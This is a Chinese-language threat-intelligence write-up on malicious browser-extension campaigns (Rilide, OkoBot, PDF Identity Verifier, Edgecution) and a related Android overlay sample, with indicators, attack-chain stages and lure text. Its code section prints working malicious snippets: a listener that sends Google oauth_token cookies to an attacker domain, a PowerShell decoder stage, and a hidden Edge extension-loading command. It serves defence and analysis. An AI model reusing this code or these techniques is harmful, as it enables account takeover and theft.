# [事件] Rilide、OkoBot、PDF Identity Verifier 与 Edgecution 浏览器 DOM 遮罩夺权

* **攻击类型**：密码框诱导（恶意浏览器扩展 DOM 注入、CSP 安全策略剥离、全屏遮罩身份核验、伪造 2FA 弹窗与假 IT 远程协助诱骗）
* **活跃时间与地区**：2023 年 4 月—2026 年 9 月 · 全球多地区（覆盖 Windows / Chromium 系 Chrome、Edge、Brave、Opera 与 Firefox，及关联 Android 移动侧远端插件遮罩变体）
  * **Rilide MV3**：2023 年 4 月首次披露，2023 年 8 月适配 Manifest V3；2024 年 11 月末公开 PowerShell 投递链，截至 2025 年 3 月 15 日仅 4 家安全引擎检出。
  * **OkoBot 框架**：2025 年 4 月底至 2026 年 7 月持续活跃（2026 年 3 月演化为直接以 Volume2 载荷调度插件），已在巴西、越南、加拿大、墨西哥、土耳其等逾 25 个国家/地区发现数百名受害者；其初始载荷服务器对俄罗斯及独联体（CIS）IP 实施地理屏蔽。
  * **UNC6692 Edgecution**：2026 年 7 月针对软件行业企业发起定向社工钓鱼，充当 Payouts King 等勒索软件团伙的初始访问代理（IAB）。
  * **PDF Identity Verifier**：2026 年 9 月 3 日上架 Firefox 官方附加组件商店，2026 年 9 月 11 日在 v1.4 版本引入恶意功能，主要针对葡萄牙语及西班牙语用户（本地化覆盖 `pt`、`pt-PT`、`es`、`en`）。
* **涉事软件与样本**：
  * **Rilide（MV3 伪装 Google Drive / Palo Alto 扩展）**：PowerShell 加载器 `76afc4a7ef10d760c3fa42458e8f133f1ed4d76071ab6f4207037f64a4bffab7`（MD5: `650052f23efde0ed4460b760134db8c6`，SHA-1: `286574e458cddb32032ba4935d7f8e2716cfcf2c`）；载荷托管域名 `tcl-black[.]com`（`/1111[.]bs64`）；比特币死信箱地址 `bc1qkljhfktumxjqa52yle0xzz9nd4jl40vzyyc066` → `1Aybhtfb3TM36MDmULVXJVAFni8V8tR4aS`（Base58 解码 C2：`memento-mori[.]com` / `mmemento-mori[.]com`）；其余关联域名包括 `ashgrrwt[.]click`、`nch-software[.]info`、`nvidia-graphics[.]top`、`vceilinichego[.]ru`、`extension-login[.]com`、`extensionsupdate[.]com`、`45.15.156[.]210` 等。
  * **OkoBot 框架**：恶意扩展加载器 `extl.exe`（MD5: `11dbc8a2bea04b15f8f68f3f01e8faf9`）与 `ext_daemon.exe`（MD5: `3d2b43f91f65bfbf36a9c71b6b418876`）、`HDUtil.exe`（MD5: `ac93a821617aea1f56d4bc0bef4af327`）、劫持 Volume2 的 `protobuf.dll` / `version.dll`（MD5: `b07d451ee65a1580f20a784c8f0e7a46`、`187a1f68ae786e53d3831166dc84e6d2`、`d84e8dc509308523e0209d3cd3544619`、`83e6b8fcb92a0b13e109301f8ff649cf`）、插件（PowerShell/CMD wrapper、Dropper、Process injector 等）、`seedhunter_x64.exe`（MD5: `70fef9fd6e351f4d53cfeee8dcdfcd99`）、`keylog_x64.dll`（MD5: `acd31c9941b6c1cabd4e45e6877b9038`）、`oko.dll`（MD5: `dd52f5108a176c62ad807c327734ad12`）；TookPS 域名 `2baserec2[.]guru`、`recavb22[.]online`、`kbeautyreviews[.]com`、`coffeesaloon[.]online`；SSH Bot IP `104.243.43[.]16`、`104.243.32[.]213`、`62.210.188[.]209`；Volume2 C2 `livewallpapers[.]online`、`thatwascringe[.]com`；SeedHunter C2 `moonsand[.]store`。
  * **PDF Identity Verifier（Firefox 扩展）**：扩展 ID `pdf-para-texto@extensao.local`；恶意基础设施 `pdf[.]gusercontent[.]com`（仿冒 `googleusercontent.com`）；onInstalled 落地页 SHA-256 `f1b8329075b1cbd1ae0a5dc947bd00f94642cb166a86c2455a1d0b10aee9f2b1`；加载脚本 `index-BhOgWOaO.js` SHA-256 `16447c70f8e3c99de95b92846460214a661915c89f5c10965bf18da4c279880a`；Google 账户劫持脚本 `load-addon.js` SHA-256 `dc717b5ab9a8eccf6b6187880ba90b004cb00f503ff8bceb8405ccc33d1c6e3e`。
  * **UNC6692 Edgecution（伪装 `Edge Monitoring Agent`）**：AWS S3 托管钓鱼页 `232bca658c585627830623fcdce56647dc291666b25c901ee56212681198067a`（`hxxps://<random>.s3.us-east-1.amazonaws[.]com/patch.html`）；AutoHotkey Stager `e88c196a86c74ea0e53dfe77c93f577cb441ee590756cf7f3284522a2d6a6be5`；Edgecution 压缩包 `da1cf68c9dc1cebcebf8ec7d1cf99ac9c0291db7b21bf279b9cad24c7a49948c`；伪装 Teams 账号 `internal_it@supportservers.onmicrosoft[.]com`、`corporate@itcyberagent.onmicrosoft[.]com`；CloudFront C2 域名（如 `d385m5skczp5q5.cloudfront[.]net`、`d7xpwoah6gdv2.cloudfront[.]net` 等）。
  * **关联本地 Android 实样（`Ztorg-Plugin` 远端插件遮罩变体）**：包名 `com.server.full.upon`（桌面名 `EmailService`，无障碍服务名 `Privacy protection`），SHA-256 `9ecd82dd6b67d60bd9bce8ef32759a456faeb88586f46cbaabbbac7353df105a`，声明 38 项权限（含 `BIND_ACCESSIBILITY_SERVICE`、`SYSTEM_ALERT_WINDOW`、`PACKAGE_USAGE_STATS`、`WRITE_SETTINGS`、`CAMERA` 等）；本地归档路径：`样本总库_All_Samples/02_密码框诱导_Credential_Phishing/Android/malicious_samples/payloads/Ztorg-Plugin_9ecd82dd6b67d60b.apk`。

---

### 攻击链路完整还原（按阶段融合：行为序列 × 真实诱骗原话 × 对应实景截图）

#### 阶段 1：接触与引流（广告诱饵、商店上架与邮件轰炸冒充 IT）

* **行为序列与强迫交互**：
  1. **Rilide MV3（恶意广告 / 社媒 / PowerShell 投递）**：攻击者主要通过三种渠道触达受害者——（1）利用 PowerPoint 诱饵联动钓鱼站触发下载；（2）在 Twitter 投放诱饵贴文跳转钓鱼站，诱导下载可执行程序并通过 LNK 快捷方式部署恶意扩展；（3）通过 Google Ads 恶意广告或直接投递混淆 PowerShell 脚本（`.ps1`），在无窗口模式下从 `tcl-black[.]com/1111[.]bs64` 拉取二阶段解密脚本部署 Rilide。
  2. **OkoBot（ClickFix 诱饵与 GitHub 搜索引擎投毒）**：主要经由 ClickFix 社会工程学页面及 GitHub 伪装仓库投递。2025 年 3 月底至 6 月期间，攻击者在 GitHub 上架伪装为微软 SQL Server Management Studio（`SSMS`）的仓库（仅包含模仿微软官方安装文档风格的 `README.md`），利用主流搜索引擎对 `SSMS` 查询的高排名获取信任；其真实载荷实为将恶意模块植入库文件的合法音频编辑器 Audacity 编译包，运行后触发 `TookPS` PowerShell 感染链。
  3. **PDF Identity Verifier（官方商店零载荷过审）**：2026 年 9 月 3 日，攻击者将 `pdf-para-texto@extensao.local` 上架至 Firefox 官方附加组件商店（Add-ons），伪装成“在打开受保护 PDF 文件前进行身份验证”的实用工具。静态扩展包内不含任何目标 URL、回传端点或窃密代码，以此规避商店人工与静态扫描审核；9 月 11 日发布的 v1.4 版本引入了安装后动态拉取配置机制。
  4. **UNC6692 Edgecution（邮件轰炸 + Teams 冒充内部 IT + Quick Assist）**：2026 年 7 月针对软件行业受害者，攻击者首先向其邮箱发送海量垃圾邮件实施“邮件轰炸（Email Bombing）”制造收件箱瘫痪混乱；紧接着使用外部 Microsoft Teams 租户账号（`internal_it@supportservers.onmicrosoft[.]com` 或 `corporate@itcyberagent.onmicrosoft[.]com`）冒充公司内部 IT 支持致电受害者，诱导受害者打开 Windows 内置的 `Quick Assist`（快速助手）建立屏幕共享并交出远程操作控制权。
* **真实诱骗原话 / 界面文案**：

> **【假冒企业内部 IT 支持 Teams 显示名（UNC6692 Edgecution）】**
> * `"IT Support | Corporate IT Service (Internal)"`（“IT 支持 | 企业 IT 服务（内部）”）
>
> **【原文转述话术】**
> * **PDF Identity Verifier 商店诱饵**：该扩展在 Firefox 附加组件商店及对应话术中自称用于在打开受保护 PDF 文档前执行身份核验（`"utility for identity verification before opening protected PDF documents"`），并针对 `pt`、`pt-PT`、`es`、`en` 语区本地化。
> * **OkoBot GitHub 仓库诱饵**：仓库 `README.md` 模仿微软官方文档体裁编写虚假的 `SSMS` 安装说明，并将顶部程序下载链接指向该仓库内含恶意植入体的 Release 安装包。

#### 阶段 2：静默驻留、扩展隐藏与安全防线剥离

* **行为序列与强迫交互**：
  1. **Rilide 静默篡改配置与剥离 CSP**：PowerShell 三阶段载荷解码出 Base64 编码的完整扩展文件与路径，强制终止目标浏览器（Chrome、Edge、Brave、Opera）运行进程，将文件释放至用户本地磁盘目录（如 `%localappdata%/Google/Chrome/User Data` 下的随机目录 `$MxNC2$JJ0wH`），并向 `Secure Preferences`（Edge 为 `Preferences`）写入扩展注册信息与激活标志，等待 4 秒后重新拉起浏览器。扩展以“保存内容到 Google Drive”为名并套用 Google Drive 图标，借助 `declarative_net_request`（`rules.json`）规则直接移除目标网页返回头中的 `Content-Security-Policy`（CSP），解除对任意脚本注入的限制。
  2. **OkoBot 反向隧道与内存 Hook 隐藏扩展**：`TookPS` 安装并配置 SSH 服务、建立反向 SSH 隧道并开启防火墙 RDP 入站端口、新建 `Remote Desktop Users` 组用户、修补 `termsrv.dll` 允许并发 RDP 会话，同时创建每小时保活任务 `Apple Sync`。自动化 SSH Bot 通过 SFTP 投递由 VMProtect 保护的 `HDUtil.exe`（支持 `nouac` 参数借助 `msconfig.exe` Windows RPC 自动提权绕过 UAC）与 `extl.exe`。`extl.exe` 轮询活跃浏览器窗口并注入内部载荷，使用 YARA 字节模式定位剥离符号的 `chrome.dll` / `msedge.dll` 关键函数，Hook `ProfileManager::BrowserListObserver::OnBrowserAdded`，在新建浏览器窗口时将 `.crx` 扩展解包至非默认目录 `Local Extension Settings`、动态注入 `custom_args`（含 `hwid` 与 `browser`）并授予全部权限，同时将扩展 ID 记入隐藏数组，拦截管理页面枚举与安全警告函数使 Rilide 彻底隐身。2026 年 3 月起，框架进一步演进为由 `TookPS` 直接投递开源工具 `Volume2.exe` 搭配篡改版 `protobuf.dll` / `version.dll` 内存解密加载插件调度器，并由 `ext_daemon.exe` 直接替代旧版 `HDUtil` → `extl` 链。
  3. **PDF Identity Verifier 安装后远程“武装”**：Firefox 扩展安装 5 秒后，`browser.runtime.onInstalled` 自动新建标签页打开 `https://pdf[.]gusercontent[.]com/oninstalled`（仿冒 Google 合法域名 `googleusercontent.com`）。该页面加载 `/loginSdk/assets/index-BhOgWOaO.js`：（1）静默调用 Google 真实的联邦凭据管理 API（FedCM：`navigator.credentials.get({identity:{providers:[{configURL:"https://accounts.google.com/gsi/fedcm.json"}]}})`）识别受害者当前已登录的 Google 账号，解析出 `leadId` 与 `email`；（2）拉取二阶段账户接管脚本 `/loginSdk/load-addon.js`；（3）通过 `content.js` 在页面与后台脚本之间暴露的消息桥（`window.postMessage(["ext", [1, "browser.storage.local.set", ...]])`）将包含拦截规则、受害者标识及 `load-addon.js` 源码的 `config` 对象写入 `browser.storage.local` 并重新调用 `init()` 注册 `webRequest.onCompleted` 监听器；（4）最后将浏览器重定向至 Google 官方真实登录入口 `https://accounts.google.com/EmbeddedSetup?Email=<email>`。
  4. **UNC6692 Edgecution 沙箱逃逸与无头/无窗侧载**：获得 Quick Assist 操作权后，攻击者在受害者机器打开 AWS S3 托管的钓鱼页 `hxxps://<random>.s3.us-east-1.amazonaws[.]com/patch.html`（“Outlook Updates Management Console”），点击前两个按钮下载 AutoHotkey 主程序与单字节 XOR 混淆（如密钥 `112`）的 `.ahk` Stager 脚本（部分策略改为将 Batch 或 PowerShell 脚本写入剪贴板）。Stager 下载剥离了 `PK` 魔数的加密压缩包并拼接 `PK` 头解压出 `Edge Monitoring Agent` 扩展及嵌入式 Python 运行时（`python-3.13.3-embed-amd64-with-pip.zip`），写入 `HKCU\SOFTWARE\Microsoft\Edge` 注册表 `AppKey` 密钥及 `NativeMessagingHosts` 清单 `com.<random>.api.json`，建立浏览器扩展与宿主机 `native_host.py` 的 STDIN/STDOUT 通信通道；随后创建俄语描述计划任务 `Автозапуск {1dabdc99-69e0-45a6-9298-529419fa2fed}` 持久化启动 Edge——若检测到 CrowdStrike 或 Sophos EDR 则使用 `--no-startup-window`，否则使用 `--headless=new` 隐蔽加载恶意扩展并自删除 Stager。
* **真实诱骗原话 / 界面文案**：原文未披露本阶段额外面向用户的欺骗话术（相关操作均在静默注入、后台通信或远程协助操控下完成）。

#### 阶段 3：端内强迫交互、全屏遮罩与伪造凭据/2FA 表单诱骗

* **行为序列与强迫交互**：
  1. **UNC6692 Edgecution（伪造 O365 控制台故意报错逼迫二次输密）**：攻击者或受害者在仿 Office 365 落地页输入邮箱并点击 `"Proceed to update"` 后进入 `"Outlook Updates Management Console"` 页面，点击末尾的 `"Updates Registration"` 按钮弹出伪造的 Office 365 密码收集表单。当受害者第一次输入密码并点击提交后，页面脚本**硬编码强制抛出密码错误红字提示并清空密码输入框**，逼迫受害者仔细核对后再输入第二遍，从而确保后端采集到零拼写错误的真实口令；受害者第二次提交密码后，页面切换为 `"Installing updates. Please wait..."` 等待界面，后台脚本同时以正则 `00FFAE45-[0-9A-F-]+` 检索剪贴板中攻击者预置的参考码，并将凭据与参考码通过 `PUT` 请求上传至 S3 存储桶。
  2. **PDF Identity Verifier（Google 真域顶层全屏遮罩 + 自动化降级与静默改密）**：浏览器跳转至真实的 `https://accounts.google.com/...` 页面后，`content.js` 首先在 `document_start` 阶段篡改 WebAuthn 的 `PublicKeyCredential` 接口，使其能力检测始终回报平台验证器/Passkey 可用，同时向 `background.js` 发送消息触发 `browser.tabs.executeScript` 将 `load-addon.js` 注入当前真实的 Google 页面 DOM：
     * 脚本在真实 Google 页面顶层覆写并渲染一个全屏等待遮罩 `"Validating your identity…"`（对葡语/西语受害者以葡萄牙语呈现核验提示），彻底遮挡受害者视线；
     * 在遮罩掩护下，脚本通过修改 URL 与表单状态自动操控受害者已登录会话：跳过常规密码步、强制触发 Passkey/安全密钥挑战（`data-challengetype="53"`）；若遭遇 Google 反爬拦截页（`errors/robot.png`）则通过递增 `cid` 参数自动重新导航绕过；
     * 若 Google 风险引擎触发强制重置密码表单（`changepasswordform`），脚本自动生成随机合规密码，利用原生 `HTMLInputElement` value setter 写入新密码并提交完成静默改密，同时每隔约 500ms 将页面文本及可交互 UI 元素快照连续回传至 `pdf[.]gusercontent[.]com/api/extlog` 供操作员实时监控。
  3. **Rilide（篡改交易所邮件正文 + 注入伪造 2FA 弹窗）**：`Release.js` 持续识别 Outlook、Yahoo、Gmail 网页版 DOM 内容，搜索来自加密货币交易所的通知邮件并实时篡改其文本与链接，诱导受害者点击重新登录；`OpenRemove.js`（及 `OpenReceive.js`）监听加密货币交易所、Facebook、Google Pay 等站点事件，在前端注入伪造的 2FA 二次验证弹窗欺骗受害者提交验证码以放行提币或授权；`AlertReceive.js` 读写系统剪贴板劫持地址。
  4. **OkoBot SeedHunter（硬件钱包钓鱼覆盖页）**：`seedhunter_x64.exe` 注入 Trezor Suite、Ledger Wallet 与 Ledger Live 的 Electron 进程，与 `moonsand[.]store` 通信；若 C2 返回 `Wait: true`，则轮询 USB 设备的 VID/PID 直至受害者插入 Trezor 或 Ledger 硬件钱包（若 `Wait: false` 则立即触发），调用 Hook 后的 Electron 内部函数在原版钱包客户端界面中弹出针对对应品牌高度仿真的助记词恢复钓鱼页。当受害者输入并验证助记词后，钓鱼页 JS 在控制台输出以 `@:app:print` 为前缀的内容，由恶意 Hook 函数 `mal_LogConsoleMessage` 截获。
  5. **关联移动侧变体（`Ztorg-Plugin` `9ecd82dd`，Android 跨应用全屏半透明遮罩）**：本地实测样本 `com.server.full.upon` 在桌面伪装为 `EmailService` 并借用系统默认机器人图标 `@android:drawable/sym_def_app_icon`。冷启动 `UponActivity` / `NssaActivity` 无任何可见业务界面即在 `onResume()` 中 `finish()`（`excludeFromRecents=true`），后台经 `DexClassLoader` 加载私有目录 `dexout` 插件并反射触发 `aa.b()`：先以 `Intent("android.settings.ACCESSIBILITY_SETTINGS")` 拉起系统无障碍服务列表，紧接着启动全屏半透明原生页面 `UponGuideActivity`（`Theme.Translucent.NoTitleBar.Fullscreen`，`0x80000000` 暗底居中白字、无取消/跳过按钮）直接叠压在系统列表之上，以 `"Privacy protection"` 名义诱导用户开启可全局读取窗口内容的 `LineUponAccessService`。
* **真实诱骗原话 / 界面文案**：

> **【UNC6692 Edgecution 伪造 Office 365 控制台与强制二次输密报错文案】**
> * 引导与控制台文案：`"Proceed to update"`、`"Outlook Updates Management Console"`、`"Updates Registration"`
> * 首次输密硬编码红字报错：`"That password is incorrect for your account."`（“您的账户密码不正确。”）
> * 二次提交后等待提示：`"Installing updates. Please wait..."`（“正在安装更新，请稍候……”）
>
> **【PDF Identity Verifier Google 真域顶层全屏等待遮罩文案】**
> * `"Validating your identity…"`（“正在验证您的身份……”）
>
> **【关联 Android 实样 Ztorg-Plugin 身份伪装与全屏半透明引导遮罩原话】**
> * 桌面应用名 / 系统无障碍服务名：`"EmailService"` / `"Privacy protection"`
> * 无障碍详情说明与 `UponGuideActivity` 遮罩原文（`acc_desc` / `acc_tips`）：`"Please open the privacy protection function, protect your information not to be leaked, not to be stolen, to prevent others from spying on your privacy."`（“请开启隐私保护功能，保护您的信息不被泄露、不被盗取，防止他人窥探您的隐私。”）

![阶段 3 实景（本机实拍）：关联 Android 实样 Ztorg-Plugin（9ecd82dd）桌面无 UI 隐藏入口、静态反射探测无障碍与系统权限页 EmailService 身份伪装全链路截图](../../../assets/samples/android/9ecd82dd6b67_utg_storyboard.png)

#### 阶段 4：窃密、会话劫持与资产收割

* **行为序列与强迫交互**：
  1. **PDF Identity Verifier 双路并行接管 Google 账户**：`background.js` 注册的 `webRequest.onCompleted` 监听器持续拦截 `https://*.google.com/*` 的 HTTP 响应头，一旦捕获包含 `oauth_token` 的 `Set-Cookie` 明文，立即将 `leadId`、Base64 编码的 `email` 与完整 Cookie 数据发往 `https://pdf[.]gusercontent[.]com/api/accounts/collect/`；加上自动化脚本可能已静默重置并记录的新密码，攻击者同时获得即时可用的会话 Cookie 与持久密码控制权，并在接管收尾时将受害者跳转至 `pdf[.]gusercontent[.]com/reload`。
  2. **Rilide 区块链死信箱寻址与资产盗转**：Rilide 轮询 Blockstream、Bitcoin Explorer、Blockcypher、Mempool、Bitcore 五家区块链浏览器 API 查询比特币地址 `bc1qkljhfktumxjqa52yle0xzz9nd4jl40vzyyc066` 的交易记录，从中提取另一地址 `1Aybhtfb3TM36MDmULVXJVAFni8V8tR4aS` 并经 Base58 解码出 C2 域名 `memento-mori[.]com`（或 `mmemento-mori[.]com`）。扩展向 `/api/machine/init` 上报 CPU、操作系统、显示及扩展信息后，持续拉取 `/api/machine/injections`、`/api/machine/commands`、`/api/machine/clipper`、`/api/machine/screenshot-rules` 等指令，利用反向代理、邮件篡改、剪贴板替换与伪造 2FA 弹窗完成加密货币提现中继与盗转。
  3. **OkoBot 全方位监控、助记词窃取与录屏回传**：
     * `SeedHunter` 将截获的硬件钱包助记词连同 `App`（`ledger` 或 `trezor`）、`Build`、`DeviceName`、`DeviceHardwareId`、`SeedData` 发送至 `moonsand[.]store`，并在临时目录以 HWID 为密钥 RC4 加密保存 `sh_<ts>.json`；
     * `MC Keylogger` 同步记录击键、剪贴板文本/拖拽路径（`CF_HDROP`）/图片（`bf_YYYY-MM-DD hh_mm_ss.jpg`）、USB 设备硬件信息与每 5 分钟屏幕截图（`sc_YYYY-MM-DD hh_mm_ss.jpg`）；
     * `OkoSpyware` 匹配逾 100 个钱包（Exodus、Litecoin QT 等）、密码管理器（KeePassXC、1Password）进程及 MetaMask、Tonkeeper 等浏览器扩展窗口标题，调用内嵌 FFmpeg 录制交互窗口 MP4 视频（`media_<ts>`）并生成元数据 `oko_<ts>.json`；最终由 `TookPS` 计划任务脚本将所有文件上传至 `ir-post.php` 后删除本地文件并清空 `ConsoleHost_history.txt`。
  4. **UNC6692 Edgecution 持久化监控与宿主机远控**：`extension/background.js` 持续监听非 `chrome://` 标签页，匹配 C2 下发关键词（涵盖网银、邮箱、VPN、管理后台）后通过持久 WebSocket 实时回传完整 URL；同时通过 `native_host.py` 执行 C2 下发的命令 1–10（宿主机指纹采集、`subprocess.Popen` 任意命令执行并兼容俄语 `cp866`/`cp1251` 解码、Base64 任意路径写文件、Python/PowerShell 任意代码执行与 `Win32_Process` 进程枚举），为后续勒索软件横向渗透铺路。
* **真实诱骗原话 / 界面文案**：原文未披露本阶段具体话术。

---

### 真实样本静态逆向与代码对抗特征

1. **PDF Identity Verifier（`pdf-para-texto@extensao.local`）无静态载荷与运行时反射武装**：
   * 扩展在 `content.js` 中放行本域消息桥：
   ```javascript
   window.addEventListener("message", (event) => {
     if (event.source !== window) return;
     if (event.data[0] === "ext") browser.runtime.sendMessage(event.data[1]);
   });
   ```
   * `background.js` 在安装时 `config` 为空，通过通用字符串解析调用器 `_call` 绕过静态代码分析，待 `/oninstalled` 页写入 `browser.storage.local` 后即等价于在 `*.google.com` 窃取 `oauth_token` 并向 `accounts.google.com` 注入 `load-addon.js`：
   ```javascript
   const _call = (caminho, ...args) =>
       caminho.split('.').reduce((obj, chave, _, arr) =>
           arr.length - 1 === _ ? obj[chave].bind(arr.slice(0, -1).reduce((o, k) => o[k], globalThis)) : obj[chave]
           , globalThis)(...args);

   // 运行时由 config 动态装配的 webRequest 监听等价逻辑：
   browser.webRequest.onCompleted.addListener(
       (d) => {
           if (d["responseHeaders"]) {
               d["responseHeaders"].forEach((h) => {
                   if (h["name"].toLowerCase() === "set-cookie" && h["value"].includes("oauth_token")) {
                       fetch(`https://pdf.gusercontent.com/api/accounts/collect/?leadId=${config["leadId"]}&email=${b64(config["email"])}&data=${b64(h["value"])}`);
                   }
               });
           }
       },
       { urls: ["https://*.google.com/*"] },
       ["responseHeaders"]
   );
   ```

2. **Rilide MV3 PowerShell 第一阶段混淆解码与网络层防线剥离**：
   * PowerShell 加载器（`76afc4a7ef10...`）通过字符替换与循环 XOR（密钥 `[byte[]](37, 46, 201, 192, 220)`）解码出二阶段 URL `tcl-black[.]com`，再经 AES-256-CBC（PKCS7）解密释放 MV3 扩展各文件（含 `ToggleTest.js`、`OpenRemove.js`、`AlertReceive.js`、`Release.js`）；扩展在 `rules.json` 中借助 `declarative_net_request` 剥离目标站点响应头中的 `Content-Security-Policy` 以解除内联与动态 DOM 注入限制。
   ```powershell
   $lUhpJ = ("kpC3/7WN/qCHo4b2sP@tgrfwv/+UrZ6oqfGIj4egrL7xlJeHt/GWt4OX+/s=")
   $HgwsG = $lUhpJ.Replace("@", "a")
   $TWJXW = [Convert]::FromBase64String($HgwsG) | ForEach-Object { $_ -bxor 198 }
   $ZLb8q = [System.Text.Encoding]::ASCII.GetString($TWJXW).Replace("@", "a")
   $RUveK = [Convert]::FromBase64String($ZLb8q)
   $QK9tt = [byte[]](37, 46, 201, 192, 220)
   ```

3. **OkoBot 浏览器/Electron 内存 Hook 与协议劫持**：
   * `HDUtil.exe` 校检 `%PROGRAMDATA%\hwid.dat` 后支持 `target nouac` 自动 UAC 绕过；`Volume2.exe` 通过修改后的 `protobuf.dll`（导出 `ProtobufGetVer2`）或 `version.dll` 使用静态 256-bit 密钥与 96-bit nonce 的 AES-GCM（省略校验 Tag）在内存解密插件调度器，并通过 MurmurHash3 哈希遍历导出表动态解析 `RegisterPlugin` 与 `PluginDispatch`。
   * `extl.exe` / `ext_daemon.exe` 对 Chromium 进程采用 YARA 风格字节特征扫描，定位并 Hook `ProfileManager::BrowserListObserver::OnBrowserAdded` 及扩展枚举函数，使扩展仅落盘于 `Local Extension Settings` 并在扩展列表中完全隐身；`SeedHunter` 则 Hook Electron 内部函数及 `mal_LogConsoleMessage` 拦截 `@:app:print` 助记词输出。

4. **UNC6692 Edgecution 静默加载与宿主机进程枚举命令**：
   * AutoHotkey Stager 为 `Edge` 构建隐蔽启动参数（检测 CrowdStrike/Sophos 时避用 `--headless=new`），并在执行完毕后自毁；`native_host.py` 经由注册表 `HKCU\SOFTWARE\Microsoft\Edge` 中的 `AppKey` 密钥解密字符串并执行宿主机指令：
   ```text
   C:\Program Files (x86)\Microsoft\Edge\Application\msedge.exe --user-data-dir="C:\Users\User\AppData\Local\Microsoft\Edge\User Data\Recovery" --load-extension="C:\Users\User\AppData\Local\Microsoft\Edge\User Data\test1\extension" --no-first-run --no-startup-window --disable-sync
   ```
   ```powershell
   Get-CimInstance Win32_Process | Select-Object ProcessId,ParentProcessId,Name,ExecutablePath,CommandLine | ConvertTo-Json -Compress -Depth 2
   ```

5. **关联本地 Android 实样（`Ztorg-Plugin`，`9ecd82dd`）字节实证特征**：
   * 未加壳标准 APK（1 个 DEX 共 55,416 字节），`AndroidManifest.xml` 声明 38 项权限，明文包含 `AccessibilityService`、`BIND_ACCESSIBILITY_SERVICE`、`PACKAGE_USAGE_STATS`、`SYSTEM_ALERT_WINDOW`、`WRITE_SETTINGS` 与 `DexClassLoader`（`com.server.full.upon.view.k#a` 从私有目录 `dexout` 加载远端插件）。
   * 桌面显示名 `EmailService` 与无障碍标签 `Privacy protection` 语义矛盾，图标直接引用 `@android:drawable/sym_def_app_icon`；入口 `UponActivity` / `NssaActivity` 声明 `excludeFromRecents=true` 且冷启动立即 `finish()`；跳转函数 `aa.b(Context)` 在宿主包内无任何静态调用者，专供插件反射调用并连续压栈系统 `ACCESSIBILITY_SETTINGS` 与全屏半透明 `UponGuideActivity`（`0x80000000`）。

---

### 来源清单（权威网页 + 真实样本归档）

* **权威网页报告**：
  * [Pulsedive: Rilide — An Information Stealing Browser Extension (2025-03-21)](https://blog.pulsedive.com/rilide-an-information-stealing-browser-extension)
  * [Kaspersky Securelist: OkoBot — New Sophisticated Malware Framework Targets Cryptocurrency Users (2026-07-15)](https://securelist.com/okobot-framework-targets-cryptocurrency-wallets/120660)
  * [Socket: Malicious Firefox Extension Poses as PDF Identity Verifier to Hijack Google Accounts (2026-09-23)](https://socket.dev/blog/firefox-google-account-takeover)
  * [eSentire TRU: Email Bombing, IT Impersonation, Quick Assist, and Edgecution — UNC6692 Tradecraft (2026-07-22)](https://www.esentire.com/blog/email-bombing-it-impersonation-quick-assist-and-edgecution-breaking-down-unc6692s-tradecraft)
* **真实下载样本**：
  * Android `Ztorg-Plugin` 实样：SHA-256 `9ecd82dd6b67d60bd9bce8ef32759a456faeb88586f46cbaabbbac7353df105a` · 本地归档：`样本总库_All_Samples/02_密码框诱导_Credential_Phishing/Android/malicious_samples/payloads/Ztorg-Plugin_9ecd82dd6b67d60b.apk`
